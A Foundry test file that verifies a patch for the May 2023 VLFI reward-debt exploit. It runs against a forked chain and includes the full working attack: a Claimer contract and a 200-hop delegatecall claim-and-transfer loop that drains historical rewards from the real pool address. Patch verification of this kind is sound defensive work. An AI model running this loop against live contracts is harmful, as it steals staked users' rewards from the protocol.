// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "forge-std/interfaces/IERC20.sol";

// Patch verification for the May 2023 VLFI_8 reward-debt reset.
//
// The fix (patch/fix.diff): cleanUserMapping() takes the account and runs on the
// receiver in _transfer() and on onBehalfOf in stake() before the balance is
// credited, so its one-time reset can no longer wipe the debt that credit sets;
// stake() adds minted * accRewardsPerShare to the receiver's rewardDebt, as
// _transfer() already does. The patched runtime in patch/runtime/<address>.hex
// is the implementation compiled with the on-chain contract's exact settings
// (built by crypto-training's scripts/build-poc-patch.mjs); the test etches it
// over the EIP-1967 implementation the proxy delegatecalls.
//
// Run: _shared/run_poc.sh 2023-05-LFI_exp -vv

interface IVLFI is IERC20 {
    function claimRewards(address to) external;
    function stake(address onBehalfOf, uint256 amount) external;
    function getRewardPerSecond() external view returns (uint256);
    function getAccRewardPerShare() external view returns (uint256);
    function getUserRewardDebt(address user) external view returns (int256);
    function getRewards(address user) external view returns (uint256);
}

/// Same layout prefix as ContractTest in test/LFI_exp.sol. claimReward() is
/// delegatecalled from Claimer, so VLFI must sit in the same slot Claimer writes.
contract LFIPatchTest is Test {
    IERC20 LFI = IERC20(0x77D97db5615dFE8a2D16b38EAa3f8f34524a0a74);
    IVLFI VLFI = IVLFI(0xfc604b6fD73a1bc60d31be111F798dd0D4137812);
    Claimer claimer;

    address constant IMPL = 0xE6E5f921C8CD480030EFb16166C3f83ABC85298D;
    string constant PATCHED_RUNTIME = "patch/runtime/0xe6e5f921c8cd480030efb16166c3f83abc85298d.hex";
    uint256 constant STAKE = 86_000 ether;
    // EIP-1967 implementation slot.
    bytes32 constant IMPL_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8549", 43_025_776);
        vm.label(address(LFI), "LFI");
        vm.label(address(VLFI), "VLFI");
        address impl = address(uint160(uint256(vm.load(address(VLFI), IMPL_SLOT))));
        assertEq(impl, IMPL, "proxy implementation");
    }

    function _applyPatch() internal {
        vm.etch(IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The DeFiHackLabs loop from test/LFI_exp.sol. Returns LFI credited to this
    /// contract (the seed is staked, so the balance left is reward profit).
    function _attack() internal returns (uint256 profit, uint256 poolBefore) {
        poolBefore = LFI.balanceOf(address(VLFI));
        deal(address(LFI), address(this), STAKE);
        claimer = new Claimer();
        LFI.approve(address(VLFI), type(uint256).max);
        VLFI.stake(address(claimer), LFI.balanceOf(address(this)));
        for (uint256 i; i < 200; ++i) {
            address newClaimer = claimer.delegate(VLFI.balanceOf(address(claimer)), address(this));
            claimer = Claimer(newClaimer);
        }
        profit = LFI.balanceOf(address(this));
    }

    /// Control: the same 200-hop claim drains LFI from the pool.
    function test_vulnerable_repeatedClaimsDrainPool() public {
        (uint256 profit, uint256 poolBefore) = _attack();
        uint256 poolAfter = LFI.balanceOf(address(VLFI));
        emit log_named_decimal_uint("vulnerable: attacker LFI profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pool LFI lost", poolBefore + STAKE - poolAfter, 18);
        assertGt(profit, 10_000 ether, "vulnerable claims should pay historical rewards");
        assertEq(poolAfter + profit, poolBefore + STAKE, "rewards come out of the pool");
    }

    /// Patched implementation: the same attack stakes 86,000 LFI and is paid nothing.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (uint256 profit, uint256 poolBefore) = _attack();
        uint256 poolAfter = LFI.balanceOf(address(VLFI));
        emit log_named_decimal_uint("patched: attacker LFI profit", profit, 18);
        emit log_named_decimal_uint("patched: pool LFI gained", poolAfter - poolBefore, 18);
        assertEq(profit, 0, "patched claims must not pay");
        assertEq(poolAfter, poolBefore + STAKE, "pool keeps the stake and pays no rewards");
    }

    /// Honest stake on behalf of another address: no historical payout, then only new emissions.
    function test_patched_honestStakeAccruesOnlyNewRewards() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        uint256 stakeAmt = 1_000 ether;
        deal(address(LFI), alice, stakeAmt);

        vm.startPrank(alice);
        LFI.approve(address(VLFI), type(uint256).max);
        VLFI.stake(bob, stakeAmt);
        vm.stopPrank();

        uint256 vlfiBal = VLFI.balanceOf(bob);
        assertGt(vlfiBal, 0, "stake mints VLFI to bob");
        assertEq(LFI.balanceOf(alice), 0, "alice's LFI is staked");

        uint256 historical = (vlfiBal * VLFI.getAccRewardPerShare()) / 1e18;
        emit log_named_decimal_uint("historical reward a zero debt would pay", historical, 18);
        assertGt(historical, 0, "accumulator is live");

        assertEq(VLFI.getRewards(bob), 0, "view shows no historical reward");
        uint256 poolAfterStake = LFI.balanceOf(address(VLFI));
        vm.prank(bob);
        VLFI.claimRewards(bob);
        emit log_named_decimal_uint("bob first claim", LFI.balanceOf(bob), 18);
        assertEq(LFI.balanceOf(bob), 0, "minted VLFI carries its debt: nothing to claim yet");
        assertEq(VLFI.balanceOf(bob), vlfiBal, "claim does not burn VLFI");
        assertEq(LFI.balanceOf(address(VLFI)), poolAfterStake, "no reward leaves the pool");

        _assertFairAccrual(bob, vlfiBal, historical);
    }

    /// Honest transfer to a fresh address (Alice was staked for by Dave): the receiver is owed nothing at once, then
    /// earns only while holding; the sender keeps what it earned before the transfer.
    function test_patched_transferToFreshHolderEarnsOnlyWhileHolding() public {
        _applyPatch();
        address dave = makeAddr("dave");
        address alice = makeAddr("alice");
        address carol = makeAddr("carol");
        uint256 stakeAmt = 1_000 ether;
        deal(address(LFI), dave, stakeAmt);
        vm.startPrank(dave);
        LFI.approve(address(VLFI), type(uint256).max);
        VLFI.stake(alice, stakeAmt);
        vm.stopPrank();

        uint256 vlfiBal = VLFI.balanceOf(alice);
        uint256 historical = (vlfiBal * VLFI.getAccRewardPerShare()) / 1e18;
        assertGt(historical, 0, "accumulator is live");

        // Alice holds for a day, then sends everything to Carol.
        vm.warp(block.timestamp + 1 days);
        vm.prank(alice);
        VLFI.transfer(carol, vlfiBal);
        uint256 aliceOwed = VLFI.getRewards(alice);
        emit log_named_decimal_uint("alice owed for her day of holding", aliceOwed, 18);
        assertEq(VLFI.getRewards(carol), 0, "fresh receiver is owed nothing yet");

        vm.prank(carol);
        VLFI.claimRewards(carol);
        emit log_named_decimal_uint("carol claim right after receiving", LFI.balanceOf(carol), 18);
        assertEq(LFI.balanceOf(carol), 0, "transferred balance does not claim history");

        vm.prank(alice);
        VLFI.claimRewards(alice);
        assertEq(LFI.balanceOf(alice), aliceOwed, "sender is paid what it earned");
        if (VLFI.getRewardPerSecond() > 0) {
            assertGt(aliceOwed, 0, "a day of emissions pays the holder");
            assertLt(aliceOwed, historical, "a day of emissions is not the historical reward");
        }
        _assertFairAccrual(carol, vlfiBal, historical);
    }

    /// One day later the holder is paid only its share of new emissions, not the historical reward.
    function _assertFairAccrual(address holder, uint256 vlfiBal, uint256 historical) internal {
        uint256 rps = VLFI.getRewardPerSecond();
        emit log_named_uint("rewardPerSecond", rps);
        if (rps == 0) return;
        uint256 supply = VLFI.totalSupply();
        int256 debt = VLFI.getUserRewardDebt(holder);
        uint256 acc = VLFI.getAccRewardPerShare();
        uint256 dt = 1 days;
        vm.warp(block.timestamp + dt);
        uint256 expected = uint256(int256((vlfiBal * (acc + ((dt * rps * 1e18) / supply))) / 1e18) - debt);
        uint256 before = LFI.balanceOf(holder);
        vm.prank(holder);
        VLFI.claimRewards(holder);
        uint256 earned = LFI.balanceOf(holder) - before;
        emit log_named_decimal_uint("holder earned after 1 day", earned, 18);
        emit log_named_decimal_uint("expected fair share", expected, 18);
        assertEq(earned, expected, "only rewards accrued while holding");
        assertGt(earned, 0, "emissions still pay a holder");
        assertLt(earned, historical, "a day of emissions is not the historical reward");
    }

    /// Called via delegatecall from Claimer, so msg.sender is that Claimer.
    function claimReward(uint256 vLFITransferAmount, address owner) external returns (address) {
        VLFI.claimRewards(owner);
        claimer = new Claimer();
        VLFI.transfer(address(claimer), vLFITransferAmount);
        return address(claimer);
    }
}

contract Claimer is Test {
    IERC20 LFI = IERC20(0x77D97db5615dFE8a2D16b38EAa3f8f34524a0a74);
    IVLFI VLFI = IVLFI(0xfc604b6fD73a1bc60d31be111F798dd0D4137812);
    Claimer claimer;

    function delegate(uint256 vLFITransferAmount, address owner) external returns (address) {
        (, bytes memory returnData) =
            msg.sender.delegatecall(abi.encodeWithSignature("claimReward(uint256,address)", vLFITransferAmount, owner));
        return abi.decode(returnData, (address));
    }
}
